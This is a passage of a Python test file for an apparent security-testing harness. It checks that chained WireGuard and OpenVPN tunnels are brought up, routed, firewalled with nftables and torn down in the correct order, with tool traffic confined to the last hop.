    assert kernel.calls.index("nft -f -") < kernel.calls.index("ip link add wg0 type wireguard")  # rules first
    assert "wg1" not in kernel.links and not kernel.said("ip -j link show")
    # the second hop's endpoint is not asked about, not dialled and not let out until the first is up
    assert plain in _rules(kernel) and inner not in _rules(kernel) and "51821" not in kernel.table

    kernel.handshakes["wg0"] = 5
    state = gate.refresh()
    assert [hop["state"] for hop in state["chain"]] == ["connected", "connecting"] and state["problem"] == "VPN 'client': connecting"
    rules = _rules(kernel)
    assert plain in rules and inner in rules and 'oifname "wg1" accept' not in rules and 'oifname "wg0" accept' not in rules
    loaded = len(kernel.calls) - 1 - kernel.calls[::-1].index("nft -f -")
    assert loaded < kernel.calls.index("ip link add wg1 type wireguard")  # the rule for its endpoint before the device
    # the tunnel inside fits the tunnel outside, and its endpoint has a host route through it and no other way
    assert "ip link set wg1 mtu 1340" in kernel.calls
    assert kernel.calls.index("ip route replace 10.100.0.1/32 dev wg0") < kernel.calls.index("ip route replace 0.0.0.0/1 dev wg1")
    assert "Endpoint = 10.100.0.1:51821" in kernel.conf["wg1"] and "Endpoint = 192.0.2.10:51820" in kernel.conf["wg0"]
    # "everything" twice: the last hop's routes did not take the first hop's away
    halves = sorted((route["dev"], route.get("metric", 0)) for route in kernel.routes if route["dst"] == "0.0.0.0/1")
    assert halves == [("wg0", 10), ("wg1", 0)]
    assert kernel._path("10.100.0.1")[0]["dev"] == "wg0" and kernel._path("192.0.2.10")[0]["dev"] == "eth1"
    assert kernel._path("10.2.10.5")[0]["dev"] == "wg1"

    kernel.handshakes["wg1"] = 5
    state = gate.refresh()
    assert state["problem"] == "" and state["interface"] == "wg1" and [hop["state"] for hop in state["chain"]] == ["connected"] * 2
    rules = _rules(kernel)
    # the whole way out: the plain network to the first endpoint, the first tunnel to the second
    # endpoint, the second tunnel for the tools, loopback, and replies to the core. Nothing else.
    assert [line for line in rules if line.endswith("accept")] == [
        'oifname "lo" accept', plain, inner, 'oifname "wg1" accept',
        "ip daddr 10.213.250.0/29 ct state established,related accept",
    ]
    assert rules.index('oifname { "wg0", "wg1" } ip daddr 10.213.250.0/29 drop') < rules.index('oifname "wg1" accept')
    assert route_problems(["10.2.10.0/24"], kernel._family(False), "wg1") == []
    generation = state["generation"]
    assert gate.refresh()["generation"] == generation and kernel.loads == 3

    # the last hop's peer goes quiet: tools get nothing, the hop before it is left alone
    kernel.handshakes["wg1"] = 600
    state = gate.refresh()
    assert state["problem"] == "VPN 'client': connecting" and 'oifname "wg1" accept' not in kernel.table and inner in _rules(kernel)
    assert "wg0" in kernel.links and "wg1" in kernel.links
    kernel.handshakes["wg1"] = 5
    assert gate.refresh()["problem"] == ""

    # the first hop's peer goes quiet: the hop it carries comes down, and comes back only after it
    del kernel.calls[:]
    kernel.handshakes["wg0"] = 600
    state = gate.refresh()
    assert [hop["state"] for hop in state["chain"]] == ["connecting", "waiting for the hop before it"]
    assert "ip link del wg1" in kernel.calls and "ip link del wg0" not in kernel.calls and "wg1" not in kernel.links
    assert 'oifname "wg1" accept' not in kernel.table and gate.refresh()["chain"][1]["restarts"] == 1
    # what is left of the routes sends a target into the first tunnel, which carries no tool traffic: refused, not leaked
    assert route_problems(["10.2.10.5"], kernel._family(False), "wg1") == ["10.2.10.5: routed through wg0 (0.0.0.0/1), not wg1"]
    kernel.handshakes["wg0"] = 5
    gate.refresh()
    assert gate.refresh()["problem"] == "" and "wg1" in kernel.links

    # the first hop's profile changes: both are new tunnels, and they come down last first
    del kernel.calls[:]
    (engagement / "vpn" / "work.conf").write_text(WORK.replace("0.0.0.0/0", "10.100.0.0/24, 10.2.0.0/16"), encoding="utf-8")
    os.utime(engagement / "vpn" / "work.conf", ns=(1, 1))
    kernel.handshakes.clear()
    state = gate.refresh()
    downs = kernel.said("ip link del") + kernel.said("ip route del")
    assert [call for call in kernel.calls if call in downs][:4] == [
        "ip link del wg1", "ip route del 10.100.0.1/32", "ip link del wg0", "ip route del 192.0.2.10/32",
    ]
    assert [hop["restarts"] for hop in state["chain"]] == [0, 0] and "wg1" not in kernel.links
    kernel.handshakes.update(wg0=5, wg1=5)
    gate.refresh()
    assert gate.refresh()["problem"] == ""

    # the gate ends: the last hop first, each with its host route, nothing left behind
    del kernel.calls[:]
    gate.close()
    assert kernel.calls == ["ip link del wg1", "ip route del 10.100.0.1/32", "ip link del wg0"]
    assert sorted(kernel.links) == ["eth0", "eth1", "lo"] and [route["dst"] for route in kernel.routes] == ["10.213.250.0/29", "172.20.0.0/24", "default"]


def test_a_hop_whose_endpoint_the_hop_before_does_not_carry_says_so(tmp_path, monkeypatch):
    kernel = Kernel()
    kernel.handshakes["wg0"] = 5
    work = WORK.replace("0.0.0.0/0", "10.100.0.0/24")
    stray = CLIENT.replace("10.100.0.1:51821", "203.0.113.7:51821")
    gate, engagement, _ = _gate(tmp_path, monkeypatch, kernel, CHAIN_SCOPE, {"work.conf": work, "client.conf": stray})
    gate.refresh()
    gate.refresh()
    state = gate.refresh()
    hop = state["chain"][1]
    # the rules would drop its handshake on the plain network for ever; the reason is given instead
    assert hop["state"] == "failed" and "the endpoint 203.0.113.7 is not reached through wg0" in hop["problem"]
    assert "'work'" in hop["problem"] and state["problem"].startswith("VPN 'client': the endpoint 203.0.113.7")
    assert "wg1" not in kernel.links and not kernel.said("ip route replace 203.0.113.7/32")  # nothing left half made
    assert 'oifname "wg1" accept' not in kernel.table

    # the hop before carries the address, but a narrower route of the machine's would take it
    # elsewhere: the host route through the hop before settles it
    import os

    (engagement / "vpn" / "client.conf").write_text(CLIENT, encoding="utf-8")
    os.utime(engagement / "vpn" / "client.conf", ns=(1, 1))
    kernel.routes.append({"dst": "10.100.0.0/25", "gateway": "172.20.0.1", "dev": "eth1"})
    assert kernel._path("10.100.0.1")[0]["dev"] == "eth1"
    gate.refresh()
    assert "ip route replace 10.100.0.1/32 dev wg0" in kernel.calls and kernel._path("10.100.0.1")[0]["dev"] == "wg0"
    kernel.handshakes["wg1"] = 5
    assert gate.refresh()["problem"] == ""

    # a later hop is never looked up by name: the question would leave by the wrong path
    named = Kernel()
    named.handshakes["wg0"] = 5
    gate, _, _ = _gate(tmp_path / "named", monkeypatch, named, CHAIN_SCOPE,
                       {"work.conf": WORK, "client.conf": CLIENT.replace("10.100.0.1", "vpn.client.example")})
    gate.refresh()
    assert "Put the address in the profile" in gate.refresh()["chain"][1]["problem"] and "wg1" not in named.links


def test_three_wireguard_hops(tmp_path, monkeypatch):
    kernel = Kernel()
    scope = CHAIN_SCOPE.replace(
        "in_scope:", "    - { name: deep, type: wireguard, config: vpn/deep.conf, adapter: wg2 }\nin_scope:"
    )
    deep = _wg_profile("10.3.99.2/32", "10.2.99.1:51822", "10.2.10.0/24, 10.2.99.1/32", private=5, extra="MTU = 1300\n")
    gate, _, _ = _gate(tmp_path, monkeypatch, kernel, scope, {"work.conf": WORK, "client.conf": CLIENT, "deep.conf": deep})
    for name in ("wg0", "wg1", "wg2"):
        gate.refresh()
        kernel.handshakes[name] = 5
    state = gate.refresh()
    assert state["problem"] == "" and state["interface"] == "wg2" and [hop["state"] for hop in state["chain"]] == ["connected"] * 3
    # heavier the further from the last hop; the last hop's routes are plain
    for call in ("ip route replace 0.0.0.0/1 dev wg0 metric 20", "ip route replace 0.0.0.0/1 dev wg1 metric 10",
                 "ip route replace 10.2.10.0/24 dev wg2", "ip route replace 10.2.99.1/32 dev wg1"):
        assert call in kernel.calls, call
    # the endpoint of the last hop is inside its own allowed networks: the host route through the
    # hop before it was put in first, and the tunnel's own route for that address did not take it over
    assert kernel._path("10.2.99.1")[0]["dev"] == "wg1" and kernel._path("10.100.0.1")[0]["dev"] == "wg0"
    assert kernel._path("10.2.10.5")[0]["dev"] == "wg2"
    assert "ip link set wg1 mtu 1340" in kernel.calls and "ip link set wg2 mtu 1300" in kernel.calls  # its own MTU is kept
    assert [line for line in _rules(kernel) if line.endswith("accept")] == [
        'oifname "lo" accept',
        'oifname != { "wg0", "wg1", "wg2" } ip daddr 192.0.2.10 udp dport 51820 accept',
        'oifname "wg0" ip daddr 10.100.0.1 udp dport 51821 accept',
        'oifname "wg1" ip daddr 10.2.99.1 udp dport 51822 accept',
        'oifname "wg2" accept',
        "ip daddr 10.213.250.0/29 ct state established,related accept",
    ]
    # the first hop's peer goes quiet: both hops it carries come down, the last one first
    del kernel.calls[:]
    kernel.handshakes["wg0"] = 600
    state = gate.refresh()
    assert kernel.said("ip link del") == ["ip link del wg2", "ip link del wg1"] and "wg0" in kernel.links
    assert [hop["state"] for hop in state["chain"]] == ["connecting"] + ["waiting for the hop before it"] * 2
    kernel.handshakes["wg0"] = 5
    for _ in range(3):
        state = gate.refresh()
    assert state["problem"] == "" and [hop["restarts"] for hop in state["chain"]] == [0, 1, 1]
    del kernel.calls[:]
    gate.close()
    assert kernel.said("ip link del") == ["ip link del wg2", "ip link del wg1", "ip link del wg0"]


def test_a_wireguard_hop_dialled_through_an_openvpn_hop(tmp_path, monkeypatch):
    from turboharness import egress
    from turboharness.policy.scope import Hop

    kernel = Kernel()
    kernel.link("tun0", "10.8.0.6/24")
    kernel.routes.append({"dst": "10.100.0.0/24", "gateway": "10.8.0.1", "dev": "tun0"})  # pushed by the OpenVPN server
    engagement = tmp_path / "engagement"
    (engagement / "vpn").mkdir(parents=True)
    (engagement / "vpn" / "client.conf").write_text(CLIENT, encoding="utf-8")
    monkeypatch.setattr(egress, "_run", kernel)
    work = egress.Tunnel(Hop(name="work", config="vpn/work.ovpn", adapter="tun0"), engagement, tmp_path / "run")
    tunnel = egress.WireGuardTunnel(Hop(name="client", type="wireguard", config="vpn/client.conf", adapter="wg1"), engagement, tmp_path / "run")
    tunnel.carrier = work
    tunnel.prepare(may_look_up=False)
    tunnel.start()
    assert tunnel.problem == "" and tunnel.alive()
    assert "ip route replace 10.100.0.1/32 via 10.8.0.1 dev tun0" in kernel.calls  # the gateway the server pushed is kept
    assert "ip link set wg1 mtu 1420" in kernel.calls  # 80 under the tun device's 1500
    tunnel.stop()
    assert kernel.calls[-2:] == ["ip link del wg1", "ip route del 10.100.0.1/32"]

    # the OpenVPN server pushed no route for the endpoint: its profile cannot say it carries it either
    kernel.routes = [route for route in kernel.routes if route["dst"] != "10.100.0.0/24"]
    tunnel.prepare(may_look_up=False)
    tunnel.start()
    assert "is not reached through tun0" in tunnel.problem and not tunnel.alive() and "wg1" not in kernel.links


def test_a_table_someone_else_changed_is_loaded_again(tmp_path, monkeypatch):
    from turboharness.egress import _in_place

    wanted = ruleset("wg1", "10.213.250.0/29", None, [(None, "192.0.2.10", 51820, "udp"), ("wg0", "10.100.0.1", 51821, "udp")], ["wg0", "wg1"])
    assert _in_place(wanted, wanted)
    assert not _in_place(wanted.replace("policy drop", "policy accept"), wanted)
    assert not _in_place("\n".join(line for line in wanted.splitlines() if '"wg0"' not in line), wanted)  # a hop's lines are gone
    assert not _in_place("", wanted)

    kernel = Kernel()
    kernel.handshakes.update(wg0=5, wg1=5)
    gate, _, _ = _gate(tmp_path, monkeypatch, kernel, CHAIN_SCOPE, {"work.conf": WORK, "client.conf": CLIENT})
    for _ in range(3):
        state = gate.refresh()
    assert state["problem"] == "" and kernel.loads == 3
    good = kernel.table
    kernel.table = "table inet th_egress {\n  chain output {\n    type filter hook output priority filter; policy drop;\n  }\n}\n"
    state = gate.refresh()
    assert kernel.loads == 4 and kernel.table == good and state["problem"] == ""
